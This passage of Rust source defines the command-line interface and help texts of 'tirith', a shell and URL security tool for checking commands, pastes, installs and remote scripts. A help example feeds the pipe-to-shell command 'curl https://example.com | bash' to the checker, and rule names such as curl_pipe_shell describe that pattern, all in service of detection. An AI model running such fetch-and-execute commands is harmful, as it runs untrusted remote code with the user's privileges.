mod assets;
mod cli;

use std::path::PathBuf;

use crate::cli::{HumanJsonFormat, HumanJsonSarifFormat};
use clap::{Parser, Subcommand};

/// The categorized command overview, as a macro so it can be `concat!`ed
/// into the long help after the task list. The `every_command_is_categorized`
/// test guards this against drift.
macro_rules! commands_by_category_text {
    () => {
        "\
COMMANDS BY CATEGORY:
  Scan & Analyze:   check paste run score diff fetch fix scan review view preview watch temp-run capsule taint intend task lab explain why visual-audit
  Status & Health:  status doctor prompt-status dashboard warnings receipt logs baseline
  Setup & Onboard:  init onboard setup install activate update version verify-self browser devcontainer codespaces
  Policy & Trust:   policy trust rule output
  Shell & System:   daemon hooks exec env path sudo ssh context persistence hygiene aliases
  Supply-chain:     package pkg ecosystem threat-db iac canary secret command-card commands attest
  Integrations:     mcp mcp-server gateway agent ai lsp license
  Forensics:        audit incident checkpoint pending share redact clipboard

Run `tirith <command> --help` for details on any command."
    };
}

/// A short task list shown after the short help, so bare `tirith`, `tirith -h`
/// and `tirith --help` all show a beginner which command does what. It only
/// prints commands; it never runs them. `tasks_help_commands_parse` checks
/// that every `tirith ...` command named here parses against the real CLI.
macro_rules! tasks_help_text {
    () => {
        "\
COMMON TASKS:
  New here?               tirith onboard   (or: tirith setup recommended --dry-run)
  Check protection        tirith status
  See recent blocks       tirith audit recent --action block
  Why was this blocked?   tirith why
  Resolve an exception    tirith trust explain PATTERN  |  tirith trust add --help
  Remove an exception     tirith trust revoke GRANT_ID
  Change profile          tirith policy profile --help
  Open the dashboard      tirith dashboard
  Upgrade                 tirith update --dry-run
  Remove shell hooks      tirith setup shell --remove --dry-run
  Scripts / JSON          tirith status --json; tirith audit recent --limit 25 --action block --json"
    };
}

/// Shown after the short help (bare `tirith` and `tirith -h`).
const TASKS_HELP: &str = concat!(
    tasks_help_text!(),
    "\n\nRun `tirith --help` for all commands by category."
);

/// The task list alone, as it also appears in the long help.
#[cfg(test)]
const TASKS_LIST: &str = tasks_help_text!();

/// The category block alone, for the `every_command_is_categorized` test.
#[cfg(test)]
const COMMANDS_BY_CATEGORY: &str = commands_by_category_text!();

/// Shown after the long help (`tirith --help`): the task list, then every
/// command by category (clap-derive cannot group subcommands itself).
const LONG_AFTER_HELP: &str = concat!(tasks_help_text!(), "\n\n", commands_by_category_text!());

#[derive(Parser)]
#[command(
    name = "tirith",
    version,
    about = "URL security analysis for shell environments",
    after_help = TASKS_HELP,
    after_long_help = LONG_AFTER_HELP
)]
struct CommandLine<C: Subcommand> {
    /// Suppress low-value advisory output (clean "no issues" lines, shadow-binary
    /// warnings, tips). Never hides errors, verdicts, JSON, or security notices.
    #[arg(long, global = true)]
    quiet: bool,

    #[command(subcommand)]
    command: C,
}

type Cli = CommandLine<Commands>;

fn parse_cli(args: Vec<std::ffi::OsString>) -> Cli {
    // Only an exact first subcommand selects the smaller graph. Clap owns
    // global flags, help, trailing operands and errors on both paths.
    if args
        .get(1)
        .and_then(|word| word.to_str())
        .is_some_and(ShellCommands::has_subcommand)
    {
        let CommandLine { quiet, command } = CommandLine::<ShellCommands>::parse_from(args);
        Cli {
            quiet,
            command: Commands::Shell(command),
        }
    } else {
        Cli::parse_from(args)
    }
}

/// Shared help text for the two `watch` spellings (`tirith watch …` and
/// `tirith checkpoint watch …`) so both surfaces document the identical
/// behavior and honesty caveats.
const WATCH_AFTER_HELP: &str = "\
What this does:
  Snapshots the current directory (plus any --paths) and your runtime state
  (env var names, $PATH, shell-rc file hashes), runs the command, then
  re-snapshots and reports: new files, modified files, $PATH additions, env
  vars added, and shell-rc modifications. A shell rc/profile file changed
  DURING the run fires a HIGH `post_run_shell_rc_modified` finding.

What this is NOT:
  - It does NOT sandbox or isolate the command. The command runs with your
    FULL privileges and can read your keychain, ssh keys, cloud creds, and the
    network. `watch` is an after-the-fact LENS, not a gate or a boundary.
  - It does NOT block. The exit code is the watched command's own exit code.
  - File snapshotting is capped to the current directory and any --paths you
    pass — it never walks all of $HOME.

--with-net-hints (EXPERIMENTAL, off by default):
  Emits best-effort network hints derived from a resolver-cache / log mtime
  delta. Best-effort hints ONLY — may miss QUIC/UDP/direct-IP; NOT a network
  monitor; not a security boundary. Absence of hints does NOT mean no network
  activity occurred.

Execution syntax:
  Arguments after `--` execute directly with their original boundaries. To use
  shell syntax such as a pipeline or redirect, pass the complete expression as
  one quoted argument.

Examples:
  tirith watch -- npm install left-pad
  tirith watch -- \"npm test | tee test.log\"
  tirith watch --paths ~/.config -- ./install.sh
  tirith watch --with-net-hints -- pip install requests
  tirith watch --json -- cargo build";

/// Shared help text for `tirith temp-run` (and its hidden `sandbox-dir`
/// alias). The honesty banner here is the SAME wording carried by the human
/// output banner, the JSON `disclaimer` field, and `docs/threat-model.md` —
/// pinned together by `help_snapshots.rs::help_temp_run`.
const TEMP_RUN_AFTER_HELP: &str = "\
FILE ISOLATION ONLY; NOT A SANDBOX.
  The command runs with full user privileges and can read your keychain, ssh
  keys, AWS creds, and the network. Use this for filesystem-impact preview
  ONLY. The ONLY thing temp-run changes is the working directory: the command
  starts in a fresh mkdtemp dir, so files it WRITES land there instead of your
  tree, and you get a diff of what it touched. Runtime sandboxing is an explicit
  tirith non-goal (see docs/threat-model.md) — temp-run is a file-isolation
  workflow, not a containment boundary.

What this does:
  mkdtemp → (optionally seed) → run the command there → diff the temp dir for
  new / modified files → prompt to delete or keep (default keep + print the
  path when non-interactive).

  Arguments after `--` are executed directly as program + argv. They are never
  joined and reparsed by an implicit shell. To request shell syntax explicitly,
  name the shell yourself: `/bin/sh -c '<command>'` on Unix or `cmd /C <command>`
  on Windows.

  --copy-repo   Seed the temp dir with a copy of the current repo, EXCLUDING
                .git/. Off by default (copying a large tree is slow); the
                default is an empty temp dir. Pure walkdir + fs::copy — no
                `cp --exclude` (GNU-only) dependency.
  --strip-env   Clear the child's environment and re-add only an allowlist
                (HOME, PATH, USER, LANG, TERM). A convenience knob, NOT secret
                scrubbing — a stripped env is still not a security boundary.
                Pure Command::env_clear() — no `env -i` (non-portable) shell-out.

Exit code:
  The watched command's own exit code (so `temp-run -- false` exits 1), except
  a usage error (2) or a setup/spawn failure (2). The filesystem diff is
  reported but never overrides the child's exit code.

JSON:
  Every --json envelope carries `\"isolation_kind\"`. Without `--capsule` it is
  `\"file_only_not_a_sandbox\"`, so a downstream consumer can never mistake plain
  temp-run for a security boundary. With `--capsule`, when an OS backend actually
  contains the run, it is `\"capsule_contained\"`; a degraded `--capsule` run that
  fell back to uncontained keeps the not-a-sandbox marker.

Examples:
  tirith temp-run -- ./script.sh
  tirith temp-run --copy-repo -- make build
  tirith temp-run --strip-env -- ./untrusted-installer.sh
  tirith temp-run --capsule -- ./untrusted-installer.sh
  tirith temp-run -- /bin/sh -c 'printf done > result.txt'
  tirith temp-run --json -- npm install left-pad";

#[derive(Clone, Copy, Debug, clap::ValueEnum)]
enum ShellReceiptChannelArg {
    Zsh,
    Fish,
    BashEnter,
    BashPreexec,
    #[value(name = "powershell")]
    PowerShell,
}

impl From<ShellReceiptChannelArg> for tirith_core::execution_state::ShellReceiptChannel {
    fn from(value: ShellReceiptChannelArg) -> Self {
        match value {
            ShellReceiptChannelArg::Zsh => Self::Zsh,
            ShellReceiptChannelArg::Fish => Self::Fish,
            ShellReceiptChannelArg::BashEnter => Self::BashEnter,
            ShellReceiptChannelArg::BashPreexec => Self::BashPreexec,
            ShellReceiptChannelArg::PowerShell => Self::PowerShell,
        }
    }
}

#[derive(Clone, Copy, Debug, clap::ValueEnum)]
enum ShellHookFamilyArg {
    Zsh,
    Fish,
    Bash,
}

impl From<ShellHookFamilyArg> for tirith_core::execution_state::ShellHookFamily {
    fn from(value: ShellHookFamilyArg) -> Self {
        match value {
            ShellHookFamilyArg::Zsh => Self::Zsh,
            ShellHookFamilyArg::Fish => Self::Fish,
            ShellHookFamilyArg::Bash => Self::Bash,
        }
    }
}

#[derive(Clone, Copy, Debug, clap::ValueEnum)]
enum HookPresenceFamilyArg {
    Powershell,
    Nushell,
}

impl From<HookPresenceFamilyArg> for tirith_core::execution_state::HookPresenceFamily {
    fn from(value: HookPresenceFamilyArg) -> Self {
        match value {
            HookPresenceFamilyArg::Powershell => Self::PowerShell,
            HookPresenceFamilyArg::Nushell => Self::Nushell,
        }
    }
}

#[derive(Clone, Copy, Debug, clap::ValueEnum)]
enum ShellApprovalOutcomeArg {
    Granted,
    Rejected,
    TimedOut,
}

impl From<ShellApprovalOutcomeArg> for tirith_core::execution_state::ShellApprovalOutcome {
    fn from(value: ShellApprovalOutcomeArg) -> Self {
        match value {
            ShellApprovalOutcomeArg::Granted => Self::Granted,
            ShellApprovalOutcomeArg::Rejected => Self::Rejected,
            ShellApprovalOutcomeArg::TimedOut => Self::TimedOut,
        }
    }
}

#[derive(Subcommand)]
enum ExecutionReceiptAction {
    Capability {
        /// Also confirm that consume/discard/reconcile accept `--cwd`. Binaries
        /// that predate `--cwd` reject this flag, so a newer zsh/fish hook that
        /// probes with it falls back to the legacy check flow instead of
        /// failing every receipt operation.
        #[arg(long)]
        require_cwd: bool,
        /// Append a fresh session UUID to the protocol line. This read-only
        /// probe does not register the shell or issue a receipt capability.
        #[arg(long)]
        new_session: bool,
    },
    Register {
        #[arg(long, value_enum)]
        family: ShellHookFamilyArg,
        #[arg(long)]
        shell_pid: u32,
    },
    /// Protocol-v1 compatibility tombstone; never returns a bearer.
    NewInstance,
    /// Protocol-v2 compatibility tombstone. Protocol v3 arms inside `check` and
    /// never accepts caller-supplied approval or warning-acknowledgement facts.
    Arm {
        #[arg(long, value_enum)]
        channel: ShellReceiptChannelArg,
        #[arg(long, value_enum)]
        approval: Option<ShellApprovalOutcomeArg>,
        #[arg(long)]
        warn_acknowledged: bool,
    },
    /// Consume an armed receipt; a success also retires (acknowledges) it.
    Consume {
        #[arg(long, value_enum)]
        channel: ShellReceiptChannelArg,
        /// Working directory the receipt was bound to (default: current directory)
        #[arg(long)]
        cwd: Option<std::path::PathBuf>,
    },
    /// Reconcile a prior consume; a durable commit is also retired (acknowledged).
    Reconcile {
        #[arg(long, value_enum)]
        channel: ShellReceiptChannelArg,
        /// Working directory the receipt was bound to (default: current directory)
        #[arg(long)]
        cwd: Option<std::path::PathBuf>,
    },
    /// Discard a receipt; a success also retires (acknowledges) it.
    Discard {
        #[arg(long, value_enum)]
        channel: ShellReceiptChannelArg,
        /// Working directory the receipt was bound to (default: current directory)
        #[arg(long)]
        cwd: Option<std::path::PathBuf>,
    },
    /// Compatibility no-op for hooks loaded before consume/discard/reconcile
    /// retired receipts themselves. Always succeeds; any token sent is drained, never used.
    Acknowledge {
        #[arg(long, value_enum)]
        channel: ShellReceiptChannelArg,
    },
}

// Preserve declaration order when flattened into the full command tree:
// completion generators and the manual consume that tree directly.
#[derive(Subcommand)]
enum ShellCommands {
    /// Internal authenticated caller-shell diagnostic. Invoked only by the
    /// loaded shell helper with a narrowly scoped protocol-v3 capability.
    #[command(name = "__shell-verification", hide = true)]
    ShellVerificationInternal {
        #[arg(value_parser = ["start", "allowed", "blocked", "status"])]
        action: String,
        #[arg(long)]
        id: Option<String>,
        #[arg(long, value_enum)]
        channel: ShellReceiptChannelArg,
    },
    /// Internal one-shot shell execution receipt protocol.
    #[command(name = "__execution-receipt", hide = true)]
    ExecutionReceiptInternal {
        #[command(subcommand)]
        action: ExecutionReceiptAction,
    },
    /// Internal: print a fresh random session ID for a newly loaded shell hook.
    #[command(name = "__session-id", hide = true)]
    SessionIdInternal,
    /// Internal: record that a PowerShell or Nushell hook loaded in the calling
    /// shell, for the hook-freshness readout of `status` and `doctor`. The
    /// record carries no secret and grants nothing. Unix only.
    #[command(name = "__hook-presence", hide = true)]
    HookPresenceInternal {
        #[arg(long, value_enum)]
        family: HookPresenceFamilyArg,
        /// Process ID of the calling shell (`$PID`, `$nu.pid`)
        #[arg(long)]
        shell_pid: u32,
    },

    /// Manage the tirith background daemon
    #[command(after_help = "\
Examples:
  tirith daemon start
  tirith daemon stop
  tirith daemon status")]
    Daemon {
        #[command(subcommand)]
        action: DaemonAction,
    },

    /// Check a command for URL security issues before execution
    #[command(after_help = "\
POSIX commands may be supplied as multiple argv parts; Tirith quotes each part
before analysis. Fish, PowerShell, and Cmd commands must be supplied as one
already-formed string after `--` because POSIX quoting cannot preserve those
grammars exactly. An unknown option before the command is a usage error
(exit 2); put a command that starts with `-` after `--`.

Examples:
  tirith check -- 'curl https://example.com | bash'
  tirith check --format json -- 'npm install suspicious-pkg'")]
    Check {
        /// Shell type for tokenization
        #[arg(long, default_value = "posix")]
        shell: String,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,

        /// JSON schema: 3 preserves the legacy contract; 4 includes recovery advice.
        /// Requires JSON output and does not change the verdict or exit code.
        #[arg(long, value_parser = clap::value_parser!(u8).range(3..=4), conflicts_with_all = ["approval_check", "execution_receipt"])]
        json_schema: Option<u8>,

        /// Force non-interactive mode
        #[arg(long)]
        non_interactive: bool,

        /// Force interactive mode
        #[arg(long)]
        interactive: bool,

        /// The interactive shell that runs the command does not treat a
        /// word-start `#` as a comment (zsh with `interactivecomments` unset,
        /// its default, or bash after `shopt -u interactive_comments`), so the
        /// text after it runs. With `--interactive` and `--shell posix` the
        /// command is also analyzed the way that shell reads it. The bash and
        /// zsh hooks report the same with `_TIRITH_INTERACTIVE_COMMENTS=0` in
        /// the environment; without either a word-start `#` starts a comment.
        #[arg(long)]
        no_interactive_comments: bool,

        /// Write approval metadata to a temp file and print its path to stdout.
        /// Used by shell hooks for the approval workflow.
        #[arg(long)]
        approval_check: bool,

        /// Internal hook channel for a one-shot execution receipt. Existing
        /// approval-check callers omit this and retain the exact legacy stdout
        /// contract.
        #[arg(
            long,
            hide = true,
            value_enum,
            requires_all = ["approval_check", "interactive"]
        )]
        execution_receipt: Option<ShellReceiptChannelArg>,

        /// Require acknowledgement for warnings (overrides policy)
        #[arg(long)]
        strict_warn: bool,

        /// Skip daemon and run analysis locally
        #[arg(long)]
        no_daemon: bool,

        /// Caller cannot enforce a block (human output is rendered as
        /// `DETECTED (shell hook cannot block in preexec mode…)` instead of
        /// `BLOCKED`). Exit codes, JSON, and audit logs are unchanged — this
        /// flag only changes the human rendering. Used by bash preexec mode
        /// where the DEBUG trap can warn but can't abort the command.
        #[arg(long)]
        warn_only: bool,

        /// Defer a non-critical block in a no-TTY context to exit 4 ("blocked,
        /// pending review") and record it in the pending registry instead of a
        /// hard block. Opt-in; CRITICAL still hard-blocks. (Or set TIRITH_DEFER=1.)
        #[arg(long)]
        defer: bool,

        /// Suppress all network activity on the hot path: skip the periodic
        /// threat-DB refresh and use cached runtime threat intelligence only.
        /// Cache misses are reported as incomplete verification without HTTP
        /// or DNS. Also honored via the TIRITH_OFFLINE environment variable.
        #[arg(long)]
        offline: bool,

        /// When the command is blocked or warned, print remediation and any
        /// verified fail-closed pipe-runner rewrite. All other transforms are
        /// guidance-only. Does not change the verdict or exit code.
        ///
        /// The canonical spelling is `--suggest`; `--suggest-safe-command` is
        /// kept as a visible (non-hidden) deprecated alias for backward
        /// compatibility. Both spellings resolve to the same internal flag.
        #[arg(long = "suggest", visible_alias = "suggest-safe-command")]
        suggest_safe_command: bool,

        /// Reference to a signed command card (M11 ch1) attesting to this
        /// command: a local path OR a URL. A URL is accepted but NEVER fetched on
        /// the hot path — it surfaces a "download this card first" hint (Info
        /// `command_card_unverified`) and is otherwise treated as if no card were
        /// present. A verified (local) card emits an Info `command_card_verified`
        /// finding but does NOT change the verdict (other findings still apply);
        /// a command that differs from the card emits a High
        /// `command_card_mismatch`. To verify a card hosted at a URL, download it
        /// to a local file first, then pass that path here. On Unix,
        /// `tirith command-card fetch <url>` does this download for you.
        #[arg(long)]
        card: Option<String>,

        // No `allow_hyphen_values`: an option `check` does not know, placed
        // before the command, is a usage error (exit 2, nothing on stdout)
        // instead of the first word of the analysed command. A caller that
        // passes a flag an older or newer tirith does not support must never
        // get a verdict for a different command than the one it sent. A
        // command that itself starts with `-` goes after `--`; everything
        // after the first command word is still taken verbatim.
        /// The command to check. Fish, PowerShell, and Cmd require one
        /// already-formed string; multi-part reconstruction is POSIX-only.
        #[arg(trailing_var_arg = true)]
        cmd: Vec<String>,
    },
}

#[derive(Subcommand)]
enum Commands {
    /// Explicit read-only review of selected dependency, hook, AI and MCP files
    Review {
        /// Replace known-surface discovery with project-relative files
        #[arg(long = "path")]
        paths: Vec<String>,
        #[arg(long)]
        json: bool,
    },
    #[command(flatten)]
    Shell(ShellCommands),

    /// Check pasted content for security issues
    #[command(after_help = "\
Examples:
  echo \"suspicious\" | tirith paste
  tirith paste --format json < clipboard.txt")]
    Paste {
        /// Shell type for tokenization
        #[arg(long, default_value = "posix")]
        shell: String,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,

        /// Force non-interactive mode
        #[arg(long)]
        non_interactive: bool,

        /// Force interactive mode
        #[arg(long)]
        interactive: bool,

        /// The interactive shell the paste lands in does not treat a
        /// word-start `#` as a comment (zsh with `interactivecomments` unset,
        /// its default, or bash after `shopt -u interactive_comments`), so the
        /// text after it runs. With `--interactive` and `--shell posix` the
        /// paste is also analyzed the way that shell reads it. The bash and
        /// zsh paste widgets report the same with
        /// `_TIRITH_INTERACTIVE_COMMENTS=0` in the environment.
        #[arg(long)]
        no_interactive_comments: bool,

        /// Path to clipboard HTML for rich-text paste analysis
        #[arg(long)]
        html: Option<String>,

        /// Attribute the paste to its clipboard source (M12 ch1). When the
        /// companion browser extension recorded a matching source, the --json
        /// output gains a top-level `clipboard_source` key with the source URL
        /// and title. Without the extension this is a graceful no-op.
        #[arg(long)]
        with_source: bool,
    },

    /// Inspect a remote script; live execution is Linux-only
    #[cfg(unix)]
    #[command(after_help = "\
Examples:
  tirith run https://get.example-tool.sh
  tirith run --capsule --script-stdin --interpreter bash https://example.com/install.sh
  tirith run --no-exec https://example.com/install.sh
  tirith run --sha256 abc123 https://example.com/install.sh")]
    Run {
        /// URL to inspect and, on Linux only, optionally execute
        url: String,

        /// Download and analyze only, don't execute
        #[arg(long)]
        no_exec: bool,

        /// Legacy compatibility spelling. Live execution is already contained by
        /// default and fails closed when required coverage is unavailable.
        #[arg(long)]
        capsule: bool,

        /// Preserve a pipe-to-shell interpreter selected by a verified safe
        /// suggestion. Requires --script-stdin; execution remains contained.
        #[arg(long, requires = "script_stdin")]
        interpreter: Option<tirith_core::runner::PipeInterpreter>,

        /// Feed reviewed bytes to the selected interpreter over stdin (Linux
        /// only). macOS refuses because it cannot guarantee complete descendant
        /// cleanup after setsid(); no fallback runs uncontained.
        #[arg(long, requires = "interpreter")]
        script_stdin: bool,

        /// Exact literal argument for the selected stdin interpreter. This
        /// narrow surface accepts only the runner's supported argv contract.
        #[arg(long, requires = "interpreter", allow_hyphen_values = true)]
        interpreter_arg: Vec<String>,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,

        /// Expected SHA-256 hash of the downloaded script (abort if mismatch)
        #[arg(long)]
        sha256: Option<String>,
    },

    /// Analyze and run a package install as a recorded transaction
    #[command(after_help = "\
A safe-install transaction: tirith analyzes an install's supply-chain risk
BEFORE running it, presents the verdict, records the transaction (a working-
directory checkpoint plus an audit entry), then runs the real install only
after the analysis and your go-ahead.

This is pre-execution install-RISK ANALYSIS plus a recorded transaction. Real
package-manager installs (`npm`, `pip`, `cargo`, and others) are not sandboxed;
contained package installation (`tirith pkg install`) is currently disabled
pending qualification of immutable named inputs. The `url` form is different: reviewed scripts execute contained by default and fail closed
when the Linux capsule cannot provide the required coverage.

The package(s) are scored with the deterministic `tirith package risk`
engine, the install command with the install-command rules, and any URL with
the URL analysis. A block refuses (bypass per policy); a warn requires
acknowledgement; an allow proceeds. Offline by default — `--online` adds
registry-API provenance signals; `--offline` / TIRITH_OFFLINE forces offline.

Backends (M6 ch1): npm, pip, cargo, apt, brew, dnf, yum, pacman, scoop,
docker, go, url. Today only npm / pip / cargo have a registry adapter wired
in, so `--online` provenance signals are available for those three only;
apt / brew / dnf / yum / pacman / scoop / docker / go ship command-complete
but signal-weak — analysis relies on the threat-DB name match and the
command-shape rules. A banner on every invocation says so plainly.

Privilege escalation: apt / dnf / yum typically need root (`sudo apt-get
install -y foo`). tirith does NOT auto-insert sudo — silent escalation would
be a surprise-execution footgun. Run the command itself with sudo when
required.

OS gating: scoop is Windows-only at the real-run step (the `--no-exec`
dry-run path still works on every OS, so review-on-Mac is fine).

tirith's own flags (--online, --offline, --no-exec, --yes, --format, --sha256)
go BEFORE the <source>; everything AFTER the source is passed verbatim to the
package manager (so `--save-dev` reaches npm, not tirith).

Examples:
  tirith install npm left-pad
  tirith install --online pip requests
  tirith install --yes cargo ripgrep
  tirith install --no-exec npm some-pkg       # analyze only, do not install
  tirith install npm some-pkg --save-dev      # --save-dev is passed to npm
  tirith install apt nginx                    # M6 ch1: signal-weak banner
  tirith install brew ripgrep
  tirith install docker alpine:latest
  tirith install docker alpine@sha256:abcdef0123...
  tirith install go github.com/spf13/cobra@latest
  tirith install scoop neovim                 # --no-exec on non-Windows
  tirith install url https://get.example-tool.sh")]
    Install {
        /// What to install: npm, pip, cargo, apt, brew, dnf, yum, pacman,
        /// scoop, docker, go, or url. The distro/docker/go backends ship
        /// command-complete but signal-weak (no registry-API adapter); the
        /// CLI prints a banner saying so on every invocation.
        #[arg(value_enum)]
        source: cli::install::InstallSource,

        /// Packages and flags passed verbatim to the package manager (or the
        /// URL for the `url` form). tirith's own flags go before <source>.
        #[arg(allow_hyphen_values = true, trailing_var_arg = true)]
        args: Vec<String>,

        /// Also consult each package's registry API (npm / PyPI / crates.io)
        /// for provenance signals. Off by default; ignored under --offline.
        #[arg(long)]
        online: bool,

        /// Force offline analysis even if --online is passed. Also honored via
        /// the TIRITH_OFFLINE environment variable.
        #[arg(long)]
        offline: bool,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,

        /// Proceed past warnings without an interactive prompt
        #[arg(long)]
        yes: bool,

        /// Analyze and record only — do NOT run the real install
        #[arg(long)]
        no_exec: bool,

        /// Expected SHA-256 of the downloaded script (url form only)
        #[arg(long)]
        sha256: Option<String>,
    },

    /// Inspect local npm and Python package artifacts and verify installed
    /// Python environments. Contained package installation is currently disabled.
    #[command(after_help = "\
Examples:
  tirith pkg inspect package-1.0.0.tgz --format json
  tirith pkg diff old.whl new.whl
  tirith pkg verify-env --target .venv requests flask
  tirith pkg receipt list

`tirith pkg install` is disabled on every host and refuses with
private_input_execution_unqualified before resolver, quarantine, checkpoint,
or package execution. --yes, --allow-degraded, sudo, and administrator access
do not enable it. Immutable named inputs must be qualified for the complete
target lifetime before contained package execution can be enabled.

`tirith pkg approve` first checks its native approval authority (x86_64 Linux
only), then refuses with the same private_input_execution_unqualified reason:
it records no approval, because nothing could redeem one. `pkg verify-env`
remains a read-only verifier, and `tirith package inspect` remains available
for local artifact inspection.")]
    Pkg {
        #[command(subcommand)]
        action: PkgAction,
    },

    /// Bind one source tree, one output tree, and one set of deployed routes
    /// into content-addressed, point-in-time receipts, signed when this
    /// installation has an audit key.
    #[command(after_help = "\
What it is:
  `attest build` hashes a source tree and an output tree into one deterministic
  digest each, plus the commit, dirty state, lockfile digests, policy hash, a
  REDACTED argv digest, and the per-file output manifest. `attest deployment`
  fetches manifest-listed routes from ONE https origin and binds the bytes that
  came back. The two verify- commands re-check what was bound.

What it is NOT:
  - not a reproducible-build claim: tirith does not run your build and cannot
    say the output came from the source;
  - not continuous monitoring: a deployment receipt describes the routes it
    fetched, at the moment it fetched them, and nothing else;
  - `attest verify-deployment` re-checks the DOCUMENT and does not re-fetch.
    Run `attest deployment` again to measure the site again.

This is a different command from `tirith pkg attest`, which binds PyPI publish
attestations for a wheel and is unaffected by anything here.

Exit codes (deliberately distinct from `tirith check`, which uses 3 for a warn
acknowledgement; per-command codes in tirith are not shared):
  0  clean     everything asked for was bound, or still matches
  1  mismatch  a bound tree or a fetched route no longer matches, a document
               failed its own integrity rules, or a target left the origin
  2  usage     a bad path, an unreadable receipt, or an invalid route map
  3  partial   something could not be measured: a cap, an unreadable tree, an
               unreachable, authenticated, or CDN-transformed route

Examples:
  tirith attest build --source . --output dist --out build.receipt.json
  tirith attest verify-build build.receipt.json --source . --output dist
  tirith attest deployment --build-receipt build.receipt.json --base-url https://app.example
  tirith attest verify-deployment deployment.receipt.json")]
    Attest {
        #[command(subcommand)]
        action: AttestAction,
    },

    /// Run adversarial training scenarios (experimental)
    #[command(after_help = "\
Examples:
  tirith lab
  tirith lab --filter powershell
  tirith lab --score
  tirith lab --non-interactive
  tirith lab --format json")]
    Lab {
        /// Filter scenarios by tag (e.g. 'powershell', 'pipe-to-shell')
        #[arg(long)]
        filter: Option<String>,

        /// Non-interactive: run all scenarios without prompting
        #[arg(long)]
        non_interactive: bool,

        /// Include a deterministic 0-100 risk score per scenario
        /// (Critical=100, High=75, Medium=50, Low=25, Info=5; max wins).
        #[arg(long)]
        score: bool,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Diagnostically assess an untrusted task envelope (preview).
    ///
    /// Reports what the envelope WOULD be allowed to do under the current
    /// policy. Executes nothing, fetches nothing, resolves no package, and
    /// writes nothing.
    Task {
        #[command(subcommand)]
        action: TaskAction,
    },

    /// Run an untrusted project inside a fail-closed OS containment capsule
    Capsule {
        #[command(subcommand)]
        action: CapsuleAction,
    },

    /// Score a URL for security risk
    #[command(after_help = "\
Examples:
  tirith score https://get.example-tool.sh
  tirith score --explain https://example.com
  tirith score --format json https://example.com")]
    Score {
        /// URL to score
        url: String,

        /// Show the full factor-by-factor breakdown of how the score was
        /// derived. Every factor is fixed and inspectable — the breakdown
        /// sums exactly to the final score, reproducible by hand.
        #[arg(long)]
        explain: bool,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Compare a URL against known-good patterns
    #[command(after_help = "\
Examples:
  tirith diff https://install.example-cli.dev
  tirith diff --format json https://install.example-cli.dev")]
    Diff {
        /// URL to analyze
        url: String,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show documentation for a detection rule
    #[command(
        after_help = "\
Examples:
  tirith explain --rule pipe_to_interpreter
  tirith explain --rule curl_pipe_shell --fix
  tirith explain --finding evt-abc:0
  tirith explain --list --category terminal",
        // ArgGroup gives `--rule`/`--finding` exact-one-of semantics; `--fix`
        // requires one of them and conflicts with `--list`.
        group = clap::ArgGroup::new("explain_target")
            .args(["rule", "finding"])
            .multiple(false)
            .required(false)
    )]
    Explain {
        /// Rule ID to explain (e.g., pipe_to_interpreter)
        #[arg(long, conflicts_with = "list")]
        rule: Option<String>,

        /// List all rules, optionally filtered by category
        #[arg(long)]
        list: bool,

        /// Filter --list by category (hostname, path, transport, terminal, command, etc.)
        #[arg(long, requires = "list")]
        category: Option<String>,

        /// Resolve a finding ID (format `<event_id>:<index>`) from the audit log to its rule, then explain it.
        #[arg(long, value_name = "FINDING_ID", conflicts_with = "list")]
        finding: Option<String>,

        /// Show only the rule's remediation ("what to do instead").
        /// Requires --rule or --finding; not valid with --list.
        #[arg(long, requires = "explain_target", conflicts_with = "list")]
        fix: bool,

        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Explain the last triggered rule
    #[command(after_help = "\
Examples:
  tirith why
  tirith why --format json")]
    Why {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Manage download receipts recorded by `tirith run`
    #[command(after_help = "\
Shows receipts for downloads performed via `tirith run` (URL, redirects,
SHA-256). Shell execution receipts are a separate store with no CLI viewer.

Examples:
  tirith receipt last
  tirith receipt list
  tirith receipt verify a1b2c3d4e5f6")]
    Receipt {
        #[command(subcommand)]
        action: ReceiptAction,
    },

    /// Manage file checkpoints for rollback (experimental)
    #[command(after_help = "\
Examples:
  tirith checkpoint create src/ Cargo.toml
  tirith checkpoint list
  tirith checkpoint restore <id>
  tirith checkpoint diff <id>
  tirith checkpoint purge")]
    Checkpoint {
        #[command(subcommand)]
        action: CheckpointAction,
    },

    /// Manage pending decisions (deferred, suppressed, restore)
    #[command(after_help = "\
Examples:
  tirith pending list
  tirith pending resolve <id> keep
  tirith pending export")]
    Pending {
        #[command(subcommand)]
        action: PendingAction,
    },

    /// Initialize tirith shell hooks
    #[command(after_help = "\
Examples:
  eval \"$(tirith init --shell zsh)\"
  eval \"$(tirith init --shell bash)\"
  tirith init --shell zsh --prompt-status   # opt-in PS1 / prompt snippet (M8 ch6)")]
    Init {
        /// Target shell (default: auto-detect)
        #[arg(long)]
        shell: Option<String>,
        /// Also append a prompt-substitution snippet so `tirith prompt-status
        /// --short` runs on every prompt redraw. Idempotent — repeated runs do
        /// not duplicate the snippet (managed by BEGIN/END markers).
